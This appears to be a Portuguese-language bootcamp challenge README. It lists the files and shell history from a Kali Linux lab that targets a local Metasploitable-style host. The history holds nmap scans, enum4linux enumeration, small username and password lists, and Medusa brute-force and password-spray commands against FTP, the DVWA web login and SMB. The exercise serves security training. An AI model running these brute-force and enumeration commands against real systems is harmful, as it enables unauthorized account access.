# Desafio-DIO
Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux


--Arquivos gerados na pasta /home/kali durante o desafio: 

192.168.56.101 
smb_users.txt  
users.txt  
'comando DVWA'
enum4_output.txt 
pass.txt   
senhas_spray.txt 
varredura.txt






--historico de comandos usados no terminal do Kali:

kali㉿kali)-[~]
└─$ history
    1  ifconfid
    2  ip
    3  ip a
    4  init 0
    5  nmap -v -T5 -sS -Pn --open 192.168.56.0/24
    6  nmap -o 192.168.56.101
    7  nmap -O 192.168.56.101
    8  nmap -A 192.168.56.101
    9  nmap -v -sS -sV -T5 -p 22 192.168.56.101
   10  nmap -v -sS -sV -T5 -p 22-445 192.168.56.101
   11  nmap -v -sS -sV -T5 -p 20-445 192.168.56.101
   12  []
   13  nmap -p 80 --scrpit dns-brute.nse nmap.org
   14  nmap -p 80 --script dns-brute.nse nmap.org
   15  ip a
   16  ping -c 3 192.168.56.101
   17  nmap -sV -p 21,22,80,445,139 192.168.56.101
   18  ftp 192.168.56.101
   19  clear
   20  echo -e "use\nmsfadmin\nadmin\nroot" > users.txt
   21  echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
   22  medusa -h 192.168.56.101 -U usesrs.txt -P pass.txt -M ftp -t 
   23  medusa -h 192.168.56.101 -U usesrs.txt -P pass.txt -M ftp -t 6
   24  medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
   25  ftp 192.168.56.101
   26  echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
   27  echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
   28  medusa -h 192.168.56.101 -U user.txt -P pass.txt -M http \\n -m PAGE: '/dvwa/login.php' \\n -m FORM: 'username=^USER^&password=^PASS^&Login=Login' \\n -m 'FAIL=Login Failed' -t 6
   29  medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \\n -m PAGE: '/dvwa/login.php' \\n -m FORM: 'username=^USER^&password=^PASS^&Login=Login' \\n -m 'FAIL=Login Failed' -t 6
   30  enum4linux -a 192.168.56.101 | tee enum4_output.txt
   31  less enum4_output.txt
   32  echo -e "user\nmsfadmin\nservice" > smb_users.txt
   33  echo -e "123456\npassword\nWelcome123\nmsfadmin" > senhas_spray.txt
   34  clear
   35  medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnet -t 2 -T  50
   36  medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T  50
   37  clear
   38  smbclient -L //192.168.56.101 -U msfadmin
   39  clear
   40  history
   41  clear
